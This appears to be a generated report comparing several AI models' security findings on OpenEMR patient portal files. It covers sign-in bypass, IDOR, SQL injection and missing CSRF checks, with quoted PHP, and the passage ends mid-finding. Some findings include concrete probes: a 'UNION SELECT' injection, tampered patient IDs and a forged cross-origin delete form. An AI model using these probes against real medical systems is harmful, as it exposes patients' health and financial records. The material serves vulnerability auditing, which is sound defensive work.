# Evidence: each audit check and each model's best-matching finding

Made by audit-compare.py. All passes. Nothing here was judged by a person.

## 1. 2.0: Sign-in bypass (patient portal pages reachable without logging in)

- File: `portal/add_edit_event_user.php`
- The list says: A visitor starts at the portal registration page and then asks for one of these pages directly; the page is served without a patient login. Root cause is in portal/verify_session.php, portal/account/register.php and interface/globals.php.
- The report gives: lines none; inputs verify_session, patient_portal_onsite_two, register.php, ignoreauth

**r1:ds:** not found

**r1:glm:** found (file + kind). line 55

```
broken access control Missing sign-in or permission check     $patientid     = $_GET['patid']; The page only checks that some patient is logged in. eid, patid and pid are never checked against $_SESSION['pid'], so a portal patient can open, edit or delete (form_action=delete, line 535) any calendar event, view another patient's name, DOB and phone numbers (line 617), or overwrite another patient's DOB (line 490).
```

**deepseek-t1:** SAME INPUT. B2403-P1-R2, line 26-32

```
security if (isset($_SESSION['pid']) && isset($_SESSION['patient_portal_onsite_two'])) {
    $pid = $_SESSION['pid'];
} else {
    session_destroy();
    header('Location: '.$landingpage.'&w');
    exit;
}
The session check is done by verifying `$_SESSION['pid']` and `$_SESSION['patient_portal_onsite_two']`. If these are not set, the user is redirected. However, if these are set but the session is not properly authenticated (e.g., session fixation), this check might not be sufficient.
```

**glm:** SAME INPUT. B2403-P1-R1, line 36-39

```
security ```
$ignoreAuth = 1;
global $ignoreAuth;

require_once("../interface/globals.php");
```
The page sets `$ignoreAuth = 1` so `interface/globals.php` will skip normal authentication; the only gate is the portal session check at lines 26-32, which does not verify any CSRF token for the POST actions (save/delete) performed at lines 150-554. A cross-site request forged against a logged-in portal patient can create, modify or delete appointments (and update DOB via line 490). Verify: no token is compared anywhere in the file; craft an HTML form posting `form_action=delete` to this URL from another origin while a portal session cookie is active.
```

**deepseek-t1-asks1:** found (file + kind). B911-P1-R1, line 150

```
security ```
if ($_POST['form_action'] == "save") {
```
The code processes user input from POST without verifying that the request is a legitimate submit from the patient portal session. There's no CSRF token validation, and the `$eid`, `$pid`, and other POST parameters can be manipulated by an attacker. Combined with the lack of input validation for many SQL queries (see below), this could allow unauthorized modification or creation of calendar events for arbitrary patients. A developer should verify that the portal session is properly validated, add CSRF tokens, and ensure the patient can only modify their own appointments.
```

**glm-asks1:** SAME INPUT. B911-P1-R1, line 116-121

```
security ```
$facility = sqlQuery("SELECT pc_facility, pc_multiple, pc_aid, facility.name
                        FROM openemr_postcalendar_events
                          LEFT JOIN facility ON (openemr_postcalendar_events.pc_facility = facility.id)
                          WHERE pc_eid = $eid");
```
`$eid` comes straight from `$_GET['eid']` (line 51) with no casting, validation, or parameter binding, so the value is concatenated directly into the SQL string. An authenticated portal patient can pass something like `eid=1 UNION SELECT ...` (or use stacked/boolean injection depending on the DB layer) to read or manipulate other tables, including patient data, since this page runs with portal authentication only (`$ignoreAuth = 1` at line 36 bypasses the standard auth include in interface/globals.php lines 560-568). This is SQL injection reachable by any logged-in portal user.
How to check by hand: log into the patient portal, request `add_edit_event_user.php?eid=1 AND 1=2` and observe the form loads with no event data, versus `eid=1 AND 1=1` which loads the event; or enable MySQL general logging and watch the raw query with attacker-controlled text. Fix direction: cast to `(int)$eid` or use a bound parameter like the codebase does elsewhere (`sqlQuery("... WHERE pc_eid = ?", array($eid))`).
```

## 2. 2.0: Sign-in bypass (patient portal pages reachable without logging in)

- File: `portal/find_appt_popup_user.php`
- The list says: A visitor starts at the portal registration page and then asks for one of these pages directly; the page is served without a patient login. Root cause is in portal/verify_session.php, portal/account/register.php and interface/globals.php.
- The report gives: lines none; inputs verify_session, patient_portal_onsite_two, register.php, ignoreauth

**r1:ds:** not found

**r1:glm:** not found

**deepseek-t1:** SAME INPUT. B2404-P1-R2, line 40-46

```
security if (isset($_SESSION['pid']) && isset($_SESSION['patient_portal_onsite_two'])) {
	    $pid = $_SESSION['pid'];
	} else {
	    session_destroy();
	    header('Location: '.$landingpage.'&w');
	    exit();
	}
Session variables are checked for existence but not for validity. If session data is tampered with, a user could potentially bypass authentication.
```

**glm:** SAME INPUT. B2404-P1-R1, line 52

```
quality include_once("../interface/globals.php");
The file sets `$ignoreAuth = 1` before including globals.php, which disables OpenEMR's standard authentication gate inside globals.php; the only access control is the manual session check at lines 40-46. Any future change to the session keys (`pid`, `patient_portal_onsite_two`) or a code path that skips that check silently exposes this page unauthenticated. Verify by reviewing globals.php's handling of `$ignoreAuth` and confirming the manual check is the sole barrier.
```

**deepseek-t1-asks1:** not found

**glm-asks1:** not found (no finding at all in this file)

## 3. 2.0: Sign-in bypass (patient portal pages reachable without logging in)

- File: `portal/get_allergies.php`
- The list says: A visitor starts at the portal registration page and then asks for one of these pages directly; the page is served without a patient login. Root cause is in portal/verify_session.php, portal/account/register.php and interface/globals.php.
- The report gives: lines none; inputs verify_session, patient_portal_onsite_two, register.php, ignoreauth

**r1:ds:** not found (no finding at all in this file)

**r1:glm:** not found

**deepseek-t1:** not found

**glm:** SAME INPUT. B2405-P1-R2, line 25-27

```
security $sql = "SELECT * FROM lists WHERE pid = ? AND type = 'allergy' ORDER BY begdate";
$res = sqlStatement($sql, array($pid));
The query itself correctly uses a bound parameter, so there is no SQL injection here; $pid comes from the authenticated session via verify_session.php. This is noted as correct practice, not a defect. No action needed beyond confirming verify_session.php always runs first (it is require_once'd at line 23 before any output, which is correct).
```

**deepseek-t1-asks1:** not found (no finding at all in this file)

**glm-asks1:** not found (no finding at all in this file)

## 4. 2.0: Sign-in bypass (patient portal pages reachable without logging in)

- File: `portal/get_amendments.php`
- The list says: A visitor starts at the portal registration page and then asks for one of these pages directly; the page is served without a patient login. Root cause is in portal/verify_session.php, portal/account/register.php and interface/globals.php.
- The report gives: lines none; inputs verify_session, patient_portal_onsite_two, register.php, ignoreauth

**r1:ds:** not found (no finding at all in this file)

**r1:glm:** not found

**deepseek-t1:** not found

**glm:** SAME INPUT. B2406-P1-R1, line 31

```
security ```php
$res = sqlStatement($query, array($pid));
```
The query is parameterized with `$pid`, which is good, but the safety of this endpoint depends entirely on how `$pid` is established in `portal/verify_session.php` (line 43: `$pid = $_SESSION['pid'];`). The file itself performs no re-validation that `$pid` is an integer patient id belonging to the logged-in session. If session data can be influenced (e.g., session fixation or a portal login flaw elsewhere), this query would leak another patient's amendments (PHI). A developer can check by confirming `$_SESSION['pid']` is only ever set from a trusted, server-side authentication step in the portal login code, and by casting/int-validating `$pid` here as defense in depth.
```

**deepseek-t1-asks1:** SAME INPUT. B913-P1-R1, line 27-31

```
security ```php
$query = "SELECT a.*,lo.title AS AmendmentBy,lo1.title AS AmendmentStatus FROM amendments a
	INNER JOIN list_options lo ON a.amendment_by = lo.option_id AND lo.list_id='amendment_from'
	LEFT JOIN list_options lo1 ON a.amendment_status = lo1.option_id AND lo1.list_id='amendment_status'
	WHERE a.pid = ? ORDER BY amendment_date DESC";
$res = sqlStatement($query, array($pid));
```
The `$pid` variable is sourced from `$_SESSION['pid']` in globals.php (line 594), which can be set from user input via `$_GET['pid']` or `$_POST['pid']` (lines 588-592) without proper authorization checks. A patient could potentially manipulate their session or directly set the `pid` parameter to access another patient's amendment records. Although a parameterized query prevents SQL injection, there is no check that the authenticated patient owns the requested pid. This is an IDOR (Insecure Direct Object Reference) vulnerability.

How to check: Verify that the `verify_session.php` file properly authenticates the user and checks that the session's pid is the same as the patient's identity. Examine if the portal allows a user to set `pid` in the URL or POST data to access other patients' records. The file `portal/verify_session.php` should validate the patient's identity against the session.
```

**glm-asks1:** SAME INPUT. B1359-P1-R1, line 31

```
security $res = sqlStatement($query, array($pid));
The query is parameterized, but `$pid` is used without any visible definition or validation in this file. In the patient portal context `$pid` is normally set by `verify_session.php` from the authenticated session; if that file (or any include path) fails to define it, or if it can be influenced by request input (e.g., register_globals or a missing session check), an attacker could pass an arbitrary `pid` and read other patients' amendment records — a broken-access-control / IDOR issue exposing PHI. A developer can verify this by reading `verify_session.php` to confirm it unconditionally sets `$pid` from the validated session and aborts on failure, and by testing the endpoint with a logged-in portal user while tampering with any `pid` request parameter to see if other patients' data is returned.
```

## 5. 2.0: Sign-in bypass (patient portal pages reachable without logging in)

- File: `portal/get_lab_results.php`
- The list says: A visitor starts at the portal registration page and then asks for one of these pages directly; the page is served without a patient login. Root cause is in portal/verify_session.php, portal/account/register.php and interface/globals.php.
- The report gives: lines none; inputs verify_session, patient_portal_onsite_two, register.php, ignoreauth

**r1:ds:** not found (no finding at all in this file)

**r1:glm:** not found

**deepseek-t1:** SAME INPUT. B2407-P1-R1, line 24-25

```
security ```php
require_once("verify_session.php");
require_once('../library/options.inc.php');
```
The session verification relies on `verify_session.php` which checks `$_SESSION['pid']` and `$_SESSION['patient_portal_onsite_two']`. However, there's no check that the current user has the right to access the specific patient's data. The `$pid` is taken directly from the session, which is good, but there's no additional authorization check to verify the user actually should access this patient's results.
```

**glm:** not found

**deepseek-t1-asks1:** not found (no finding at all in this file)

**glm-asks1:** not found (no finding at all in this file)

## 6. 2.0: Sign-in bypass (patient portal pages reachable without logging in)

- File: `portal/get_medications.php`
- The list says: A visitor starts at the portal registration page and then asks for one of these pages directly; the page is served without a patient login. Root cause is in portal/verify_session.php, portal/account/register.php and interface/globals.php.
- The report gives: lines none; inputs verify_session, patient_portal_onsite_two, register.php, ignoreauth

**r1:ds:** not found (no finding at all in this file)

**r1:glm:** not found (no finding at all in this file)

**deepseek-t1:** not found

**glm:** SAME INPUT. B2408-P1-R1, line 28

```
security $res = sqlStatement($sql, array($pid));
The query correctly binds `$pid` as a parameter, so there is no SQL injection here — but `$pid` comes solely from `$_SESSION['pid']` set in verify_session.php (line 43) with no re-validation that it is an integer or that the session actually belongs to an authenticated patient beyond the two isset checks. If any other portal page writes `$_SESSION['pid']` from request input without validation, this becomes an IDOR (patient A viewing patient B's medications). The session check itself (portal/verify_session.php lines 42-48) only tests that the keys exist, not their integrity. A developer can manually set `$_SESSION['pid']` to another patient's id in a test session and confirm this page renders that patient's medication list.
```

**deepseek-t1-asks1:** not found (no finding at all in this file)

**glm-asks1:** not found (no finding at all in this file)

## 7. 2.0: Sign-in bypass (patient portal pages reachable without logging in)

- File: `portal/get_patient_documents.php`
- The list says: A visitor starts at the portal registration page and then asks for one of these pages directly; the page is served without a patient login. Root cause is in portal/verify_session.php, portal/account/register.php and interface/globals.php.
- The report gives: lines none; inputs verify_session, patient_portal_onsite_two, register.php, ignoreauth

**r1:ds:** not found (no finding at all in this file)

**r1:glm:** not found (no finding at all in this file)

**deepseek-t1:** SAME INPUT. B2409-P1-R1, line 40-41

```
security $sql = "SELECT url, id, mimetype FROM `documents` WHERE `foreign_id` = ?";
    $fres = sqlStatement($sql, array($pid));
The `$pid` is from `$_SESSION['pid']` which is set in `verify_session.php`. While the query is parameterized, the session variable could potentially be tampered with if the session is not properly secured. However, this is a lower risk since the session should be authenticated. A developer should check that the session is properly secured to prevent PID tampering.
```

**glm:** SAME INPUT. B2413-P1-R3, line 40-41

```
security ```
    $sql = "SELECT url, id, mimetype FROM `documents` WHERE `foreign_id` = ?";
    $fres = sqlStatement($sql, array($pid));
```
`$pid` comes from the session (verify_session.php) and is used unvalidated — acceptable given the session check, but the query fetches ALL documents where foreign_id = pid with no category/mimetype restriction and no audit logging of the bulk export; a HIPAA-sensitive bulk download with no audit trail. Check by hand: download the zip and review audit log for an entry recording the export.
```

**deepseek-t1-asks1:** SAME INPUT. B914-P1-R1, line 30

```
security require_once("verify_session.php");
The file includes a session verification but does not verify that the user has permission to access the specific patient's documents. The `$pid` variable is used directly from the session without checking if the logged-in user has authorization for that patient. This is an IDOR (Insecure Direct Object Reference) vulnerability where a patient could potentially access another patient's documents if they can manipulate their session's `pid` value.

How to check: Review the patient portal authentication system and verify that the current user's authorization is checked against the patient ID before accessing documents.

---
```

**glm-asks1:** not found (no finding at all in this file)

## 8. 2.0: Sign-in bypass (patient portal pages reachable without logging in)

- File: `portal/get_problems.php`
- The list says: A visitor starts at the portal registration page and then asks for one of these pages directly; the page is served without a patient login. Root cause is in portal/verify_session.php, portal/account/register.php and interface/globals.php.
- The report gives: lines none; inputs verify_session, patient_portal_onsite_two, register.php, ignoreauth

**r1:ds:** not found (no finding at all in this file)

**r1:glm:** not found (no finding at all in this file)

**deepseek-t1:** SAME INPUT. B2411-P1-R1, line 29

```
security ```php
    $res = sqlStatement($sql, array($pid));
```
The `$pid` variable is used in the SQL query but is not defined or validated within this file. It appears to be intended to come from the session (`$_SESSION['pid']`), but `verify_session.php` sets `$pid = $_SESSION['pid']` only when the patient is authenticated. However, if `verify_session.php` is not included or the session is not properly set, `$pid` could be undefined or attacker-controlled. A missing or unvalidated `$pid` could allow an attacker to query another patient's medical problems if they can influence this value. This is a potential IDOR (Insecure Direct Object Reference) vulnerability.
```

**glm:** SAME INPUT. B2411-P1-R2, line 25-29

```
security ```
require_once("verify_session.php");
...
$res = sqlStatement($sql, array($pid));
```
The query is parameterized, which is good, but the file outputs HTML directly with no `Content-Type` header and no CSRF/session-hardening headers; more importantly, the data returned (patient problem list) is sensitive PHI and this endpoint has no rate limiting or audit logging of the access. Combined with the weak session check in `verify_session.php`, this makes the endpoint a target for automated scraping of patient data. Check by hand: review `interface/globals.php` (not provided — needed to confirm whether audit logging or access controls are applied globally) and confirm whether `sqlStatement` here triggers an audit event for this patient-data read.
```

**deepseek-t1-asks1:** not found (no finding at all in this file)

**glm-asks1:** not found (no finding at all in this file)

## 9. 2.0: Sign-in bypass (patient portal pages reachable without logging in)

- File: `portal/get_profile.php`
- The list says: A visitor starts at the portal registration page and then asks for one of these pages directly; the page is served without a patient login. Root cause is in portal/verify_session.php, portal/account/register.php and interface/globals.php.
- The report gives: lines none; inputs verify_session, patient_portal_onsite_two, register.php, ignoreauth

**r1:ds:** not found (no finding at all in this file)

**r1:glm:** not found (no finding at all in this file)

**deepseek-t1:** SAME INPUT. B2412-P1-R1, line 37

```
security ```php
$pending = $appsql->getPortalAudit($pid, 'review');
```
The `$pid` variable is assumed to be from the session (set in verify_session.php). However, `getPortalAudit` uses `$patientid` in a prepared statement (line 86 of appsql.class.php), so this is safe from injection. But it relies on `$_SESSION['pid']` being set correctly. If the session is not properly validated, an attacker might be able to access another patient's data. Verify that verify_session.php properly restricts the patient ID to the authenticated user.
```

**glm:** SAME INPUT. B2412-P1-R1, line 37

```
security ```php
$pending = $appsql->getPortalAudit($pid, 'review');
```
`$pid` originates from `$_SESSION['pid']` (set in verify_session.php line 43) and is passed as a bound parameter here, so this line itself is safe; the security-relevant issue is that `verify_session.php` only checks that `$_SESSION['pid']` and `$_SESSION['patient_portal_onsite_two']` are set — there is no re-validation of the session against the database or of session integrity, so a tampered or fixed session cookie granting `pid` yields full access to that patient's demographics, insurance, and immunizations rendered by this page. Verify by setting those two session keys manually (e.g., via a session-fixation test) and loading get_profile.php without ever authenticating.
```

**deepseek-t1-asks1:** not found

**glm-asks1:** SAME INPUT. B1523-P1-R1, line 24-36

```
security ```
require_once("verify_session.php");
require_once("./../library/report.inc");
...
$appsql = new ApplicationTable();
$pending = $appsql->getPortalAudit($pid, 'review');
```
`$pid` is used at line 37 (and later at lines 85-86, 115, 123, 130, 139) without being defined or sanitized in this file. It presumably comes from the session via `verify_session.php` — I need the file `portal/verify_session.php` to confirm whether `$pid` is properly authenticated, bound to the logged-in portal user, and registered as a session variable rather than taken from `$_GET`/`$_POST`/`$_COOKIE`. If `$pid` is request-controlled, this is an IDOR: any portal patient could read another patient's demographics, insurance, and immunizations by changing the pid. Verify by reading verify_session.php and by requesting get_profile.php with a modified pid parameter as a logged-in portal user.
```

## 10. 2.0: Sign-in bypass (patient portal pages reachable without logging in)

- File: `portal/portal_payment.php`
- The list says: A visitor starts at the portal registration page and then asks for one of these pages directly; the page is served without a patient login. Root cause is in portal/verify_session.php, portal/account/register.php and interface/globals.php.
- The report gives: lines none; inputs verify_session, patient_portal_onsite_two, register.php, ignoreauth

**r1:ds:** found (file + kind). line 60

```
missing authorization / IDOR Missing sign-in or permission check $pid = $_REQUEST['hidden_patient_code'] > 0 ? $_REQUEST['hidden_patient_code'] : $pid; A request-supplied hidden_patient_code overrides the authenticated session pid, so a signed-in patient can view and post payments against any other patient's account.
```

**r1:glm:** found (file + kind). line 60

```
Broken access control (IDOR) Missing sign-in or permission check $pid = $_REQUEST['hidden_patient_code'] > 0 ? $_REQUEST['hidden_patient_code'] : $pid; The patient ID from the authenticated session ($_SESSION['pid'], line 29) is overwritten by attacker-supplied request input with no authorization check. A portal patient edits hidden_patient_code (or form_pid, line 183) and can view another patient's name/balances and post payments against any patient.
```

**deepseek-t1:** SAME INPUT. B2622-P1-R2, line 1-41

```
security session_start();
if (isset($_SESSION['pid']) && isset($_SESSION['patient_portal_onsite_two'])) {
    $pid = $_SESSION['pid'];
    $ignoreAuth = true;
    require_once(dirname(__FILE__) . "/../interface/globals.php");
} else {
    session_destroy();
    $ignoreAuth = false;
    require_once(dirname(__FILE__) . "/../interface/globals.php");
    if (! isset($_SESSION['authUserID'])) {
        $landingpage = "index.php";
        header('Location: ' . $landingpage);
        exit();
    }
}
The authentication logic is inconsistent. If the session has `pid` and `patient_portal_onsite_two` set, it bypasses authentication (`$ignoreAuth = true`). This could allow unauthorized access if session variables are manipulable.
```

**glm:** SAME INPUT. B2622-P1-R1, line 60

```
security ```
$pid = $_REQUEST['hidden_patient_code'] > 0 ? $_REQUEST['hidden_patient_code'] : $pid;
```
A patient portal user (authenticated only via `$_SESSION['pid']` with `$ignoreAuth = true`) can override `$pid` to any other patient's id via the `hidden_patient_code` request parameter, and the page then displays and posts payments for that patient — an IDOR/broken access control allowing cross-patient data access and payment posting. Verify by logging into the patient portal as patient A, submitting the form with `hidden_patient_code` set to patient B's pid, and observing patient B's balances load.
```

**deepseek-t1-asks1:** found (file + kind). B2306-P1-R1, line 60

```
security ```php
$pid = $_REQUEST['hidden_patient_code'] > 0 ? $_REQUEST['hidden_patient_code'] : $pid;
```
The `$pid` variable is overwritten by `$_REQUEST['hidden_patient_code']` without validating it against the authenticated session. An attacker can change the `hidden_patient_code` parameter to access or modify payment information for any patient. This is an IDOR (Insecure Direct Object Reference) vulnerability. The code should check if the submitted `pid` matches the session's `pid` or if the user has proper authorization.
```

**glm-asks1:** SAME INPUT. B2306-P1-R1, line 26-41

```
security ```php
session_start();

if (isset($_SESSION['pid']) && isset($_SESSION['patient_portal_onsite_two'])) {
    $pid = $_SESSION['pid'];
    $ignoreAuth = true;
```
Same weak `$ignoreAuth` gate as paylib.php: session-variable presence substitutes for real authentication, and there is no CSRF token on the form_save POST that writes financial transactions. Developer check: forge a POST to this file with a valid portal session and no token; observe the payment posts.
```

## 11. 2.0: Sign-in bypass (patient portal pages reachable without logging in)

- File: `portal/messaging/messages.php`
- The list says: A visitor starts at the portal registration page and then asks for one of these pages directly; the page is served without a patient login. Root cause is in portal/verify_session.php, portal/account/register.php and interface/globals.php.
- The report gives: lines none; inputs verify_session, patient_portal_onsite_two, register.php, ignoreauth

**r1:ds:** not found

**r1:glm:** not found

**deepseek-t1:** SAME INPUT. B2427-P1-R3, line 24-43

```
security ```
if (isset($_SESSION['pid']) && isset($_SESSION['patient_portal_onsite_two'])) {
    $_SESSION['whereto'] = 'profilepanel';
    $pid = $_SESSION['pid'];
    $ignoreAuth = true;
    require_once(dirname(__FILE__) . "/../../interface/globals.php");
    define('IS_DASHBOARD', false);
    define('IS_PORTAL', $_SESSION['portal_username']);
} else {
    session_destroy();
    $ignoreAuth = false;
    require_once(dirname(__FILE__) . "/../../interface/globals.php");
    if (! isset($_SESSION['authUserID'])) {
        $landingpage = "index.php";
        header('Location: ' . $landingpage);
        exit();
    }

    define('IS_DASHBOARD', $_SESSION['authUser']);
    define('IS_PORTAL', false);
}
```
The code determines the authentication mode based on session variables. However, the check `isset($_SESSION['pid']) && isset($_SESSION['patient_portal_onsite_two'])` may be insufficient; an attacker might be able to set these session variables to bypass authentication entirely. The code also calls `session_destroy()` in the else branch, which destroys the session and then the subsequent code tries to use `$_SESSION['authUserID']` - but the session is already destroyed, so it will always be null and the script will redirect to login. This is a logic bug. A developer should check by tracing the session lifecycle to ensure proper flow.

---
```

**glm:** SAME INPUT. B2427-P1-R3, line 24-30

```
security ```
if (isset($_SESSION['pid']) && isset($_SESSION['patient_portal_onsite_two'])) {
    $_SESSION['whereto'] = 'profilepanel';
    $pid = $_SESSION['pid'];
    $ignoreAuth = true;
    require_once(dirname(__FILE__) . "/../../interface/globals.php");
```
`$ignoreAuth = true` bypasses OpenEMR's standard authentication gate in globals.php, trusting only the presence of two session keys. The same pattern is in handle_note.php lines 24-26. Any code path that sets `$_SESSION['pid']` without full portal authentication (e.g. a partially-completed login or a script that seeds the session) grants access to the messaging page and its data. The file also never verifies `$_SESSION['pid']` corresponds to the mail owner used in queries. Check by hand: review interface/globals.php handling of `$ignoreAuth` and confirm no additional portal-token check occurs; then audit all writers of `$_SESSION['pid']`.
```

**deepseek-t1-asks1:** SAME INPUT. B2293-P1-R1, line 30

```
security define('IS_PORTAL', $_SESSION['portal_username']);
This defines a constant based on session data. If the session is not properly validated, an attacker could potentially set `portal_username` to another user's name and gain access to that user's messages. The initial session check only verifies that `pid` and `patient_portal_onsite_two` are set, but doesn't verify the actual user identity cryptographically. The developer should ensure that `pid` and `portal_username` are consistently tied to the authenticated session.
```

**glm-asks1:** SAME INPUT. B2293-P1-R1, line 23-43

```
security session_start();
if (isset($_SESSION['pid']) && isset($_SESSION['patient_portal_onsite_two'])) {
    ...
    $ignoreAuth = true;
The portal branch sets $ignoreAuth = true based only on session flags; correctness depends entirely on how interface/globals.php honors ignoreAuth and on session fixation/timeout handling (see interface/globals.php, not provided). If globals.php skips authentication when ignoreAuth is set without re-checking the portal session token, an attacker with a stolen/fixed PHPSESSID gains patient access. Check by reviewing how globals.php treats $ignoreAuth and testing with a replayed session cookie.
```

## 12. 2.0: Sign-in bypass (patient portal pages reachable without logging in)

- File: `portal/messaging/secure_chat.php`
- The list says: A visitor starts at the portal registration page and then asks for one of these pages directly; the page is served without a patient login. Root cause is in portal/verify_session.php, portal/account/register.php and interface/globals.php.
- The report gives: lines none; inputs verify_session, patient_portal_onsite_two, register.php, ignoreauth

**r1:ds:** not found (no finding at all in this file)

**r1:glm:** found (file + kind). line 462

```
Information disclosure (online list) Information exposure $onlines = $this->getModel()->getOnline(false); Any authenticated user, including a portal patient, can request ?action=ping&username=currentol and receive the full onsite_online table: every online user's IP address, username and user id. Staff IPs and activity leak to patients.
```

**deepseek-t1:** SAME INPUT. B2413-P1-R1, line 26-45

```
security ```php
if (isset($_SESSION['pid']) && isset($_SESSION['patient_portal_onsite_two'])) {
    $pid = $_SESSION['pid'];
    $ignoreAuth = true;
    require_once(dirname(__FILE__) . "/../../interface/globals.php");
    define('IS_DASHBOARD', false);
    define('IS_PORTAL', $_SESSION['pid']);
} else {
    session_destroy();
    ...
}
```
If neither condition is true, the session is destroyed, and then `globals.php` is included. However, if `$_SESSION['authUserID']` is set, the user will be treated as a dashboard user. An attacker with a valid session but without `pid` or `patient_portal_onsite_two` could potentially be treated as a dashboard user if their session has `authUserID` set. The developer should verify the authentication logic.
```

**glm:** SAME INPUT. B2413-P1-R1, line 33-46

```
security ```
} else {
    session_destroy();
    $ignoreAuth = false;
    require_once(dirname(__FILE__) . "/../../interface/globals.php");
    if (! isset($_SESSION['authUserID'])) {
```
In the non-portal branch, `session_destroy()` is called BEFORE `require globals.php`; globals.php may itself call session_start() and repopulate, but destroying the session before knowing the user is authenticated can log out a dashboard user mid-request if the branch is reached erroneously (e.g. portal keys absent but user actually authenticated via OpenEMR's own session). Also `session_destroy()` does not unset `$_SESSION`, so subsequent code still reads stale keys. Verify by hitting the chat as a dashboard user whose session lacks `patient_portal_onsite_two` and checking whether their main-app session survives.
```

**deepseek-t1-asks1:** SAME INPUT. B2308-P1-R1, line 27-30

```
security ```
if (isset($_SESSION['pid']) && isset($_SESSION['patient_portal_onsite_two'])) {
    $pid = $_SESSION['pid'];
    $ignoreAuth = true;
    require_once(dirname(__FILE__) . "/../../interface/globals.php");
    define('IS_DASHBOARD', false);
    define('IS_PORTAL', $_SESSION['pid']);
} else {
    session_destroy();
    $ignoreAuth = false;
    require_once(dirname(__FILE__) . "/../../interface/globals.php");
    if (! isset($_SESSION['authUserID'])) {
        $landingpage = "index.php";
        header('Location: '.$landingpage);
        exit;
    }
```
In the portal branch, `$ignoreAuth = true` is set before requiring `globals.php`. This tells OpenEMR to skip authentication. If an attacker can manipulate session variables (e.g., via session fixation or injection), they could access the chat as a portal user without valid authentication.
```

**glm-asks1:** SAME INPUT. B923-P1-R1, line 27-32

```
security ```
if (isset($_SESSION['pid']) && isset($_SESSION['patient_portal_onsite_two'])) {
    $pid = $_SESSION['pid'];
    $ignoreAuth = true;
    require_once(dirname(__FILE__) . "/../../interface/globals.php");
```
The script trusts only the presence of `$_SESSION['pid']` and `$_SESSION['patient_portal_onsite_two']` to set `$ignoreAuth = true`. It never verifies that the portal session was actually authenticated (e.g., no check of `$_SESSION['portal_username']`, auth token, or re-validation against the portal patient table). Any code path that can plant those two session keys (session fixation, another vulnerable script, or a shared session) grants an attacker full access to this "secure" chat, including reading all messages. Note also that `interface/globals.php` itself only honors `$ignoreAuth_onsite_portal_two` (line 562), not `$ignoreAuth`, so the two files disagree about which flag bypasses auth — the portal branch here may actually be re-authenticated (or fail) depending on the version of globals.php. Verify by logging in as a patient, copying the session cookie, unsetting the real auth keys in the session store, and reloading the page; also grep for where `patient_portal_onsite_two` is set.
```

## 13. 2.0: Sign-in bypass (patient portal pages reachable without logging in)

- File: `portal/report/pat_ledger.php`
- The list says: A visitor starts at the portal registration page and then asks for one of these pages directly; the page is served without a patient login. Root cause is in portal/verify_session.php, portal/account/register.php and interface/globals.php.
- The report gives: lines none; inputs verify_session, patient_portal_onsite_two, register.php, ignoreauth

**r1:ds:** SAME INPUT. line 25

```
authentication bypass via $ignoreAuth Missing sign-in or permission check $ignoreAuth = true; `$ignoreAuth = true` is set before `globals.php` is included, which in OpenEMR skips the normal login/session check for this page, so the patient ledger of charges/payments can be loaded without an authenticated session.
```

**r1:glm:** not found

**deepseek-t1:** SAME INPUT. B2623-P1-R1, line 45

```
security $pat_pid = $_GET['patient_id'];

The patient_id parameter is used directly in SQL queries (e.g., line 568: `AND fe.pid = ?`) without sanitization or session-based authorization. While the queries use prepared statements, the lack of authorization means any authenticated portal user could potentially view another patient's financial data by changing the patient_id in the URL. The `verify_session.php` include only checks that a patient is logged in, not that they are authorized to access the specific patient's data.
```

**glm:** SAME INPUT. B2623-P1-R1, line 24-26

```
security ```
require_once("./../verify_session.php");
$ignoreAuth = true;
global $ignoreAuth;
```
The script includes `portal/verify_session.php` (which authenticates the *patient portal* session and sets `$ignoreAuth = true` itself at its line 52), but then this file immediately re-declares `$ignoreAuth = true` as a global before `interface/globals.php` runs. The net effect is that the standard OpenEMR authentication is bypassed. The portal session check only passes if `$_SESSION['pid']` and `$_SESSION['patient_portal_onsite_two']` are set, so an unauthenticated request is redirected — but note the ACL check that would normally gate this financial report was deliberately commented out (line 48: `//if (! acl_check('acct', 'rep')) die(xlt("Unauthorized access."));`). Any patient-portal user (or, depending on how `interface/globals.php` treats `$ignoreAuth`, potentially any request that reaches it with a portal session) can request any `patient_id` via `$_GET['patient_id']` and view that patient's full financial ledger (charges, payments, adjustments, DOB, etc.) — an IDOR / broken-access-control exposure of financial PHI across patients. A developer can verify by logging in as portal patient A and requesting `pat_ledger.php?patient_id=<B's pid>&form=1&form_refresh=1` and observing B's ledger is rendered.
```

**deepseek-t1-asks1:** SAME INPUT. B2299-P1-R1, line 24-26

```
security ```
require_once("./../verify_session.php");
$ignoreAuth = true;
global $ignoreAuth;
```
The `$ignoreAuth` variable is set to `true` after requiring `verify_session.php`, but this variable may be used by subsequent included files to bypass authentication. The `$ignoreAuth` flag is likely intended to be set before requiring session verification, but here it's set after. This could allow unauthorized access if any included file checks this variable. A developer should check how `$ignoreAuth` is used in included files like `globals.php` and verify that the portal session authentication is properly enforced.
```

**glm-asks1:** SAME INPUT. B2299-P1-R1, line 24-26

```
security ```
require_once("./../verify_session.php");
$ignoreAuth = true;
global $ignoreAuth;
```
The script includes the session verification file but then immediately sets `$ignoreAuth = true`, which OpenEMR's `globals.php` honors to skip authentication and ACL checks. Combined with the commented-out ACL check on line 48 (`//if (! acl_check('acct', 'rep'))...`), this means any unauthenticated visitor can request this page directly and pull a patient's full financial ledger (charges, payments, adjustments, unapplied credits) by supplying an arbitrary `patient_id` GET parameter. This is a broken-access-control / PHI disclosure issue in a medical application. To verify: log out (or use a fresh browser session), then request `portal/report/pat_ledger.php?form=1&patient_id=1` and observe that patient 1's ledger renders without login.
```

## 14. 2.0: Sign-in bypass (patient portal pages reachable without logging in)

- File: `portal/report/portal_custom_report.php`
- The list says: A visitor starts at the portal registration page and then asks for one of these pages directly; the page is served without a patient login. Root cause is in portal/verify_session.php, portal/account/register.php and interface/globals.php.
- The report gives: lines none; inputs verify_session, patient_portal_onsite_two, register.php, ignoreauth

**r1:ds:** not found

**r1:glm:** found (file + kind). line 89

```
All authorization gates hardcoded to true Missing sign-in or permission check $auth_med      = true; //acl_check('patients'  , 'med'); Lines 84-90 replace every acl_check with true, so the guards on medical issues, procedures and encounter forms (e.g. lines 925, 997) never restrict anything for the signed-in portal user.
```

**deepseek-t1:** SAME INPUT. B2624-P1-R1, line 41-43

```
bug $ignoreAuth = true;
    global $ignoreAuth;
`$ignoreAuth` is set to `true` before including `globals.php`. This will bypass authentication checks if `globals.php` or other included files use `$ignoreAuth`. This is a serious security vulnerability because it disables authentication for this entire page.
```

**glm:** SAME INPUT. B2624-P1-R1, line 32-39

```
security ```
if (isset($_SESSION['pid']) && isset($_SESSION['patient_portal_onsite_two'])) {
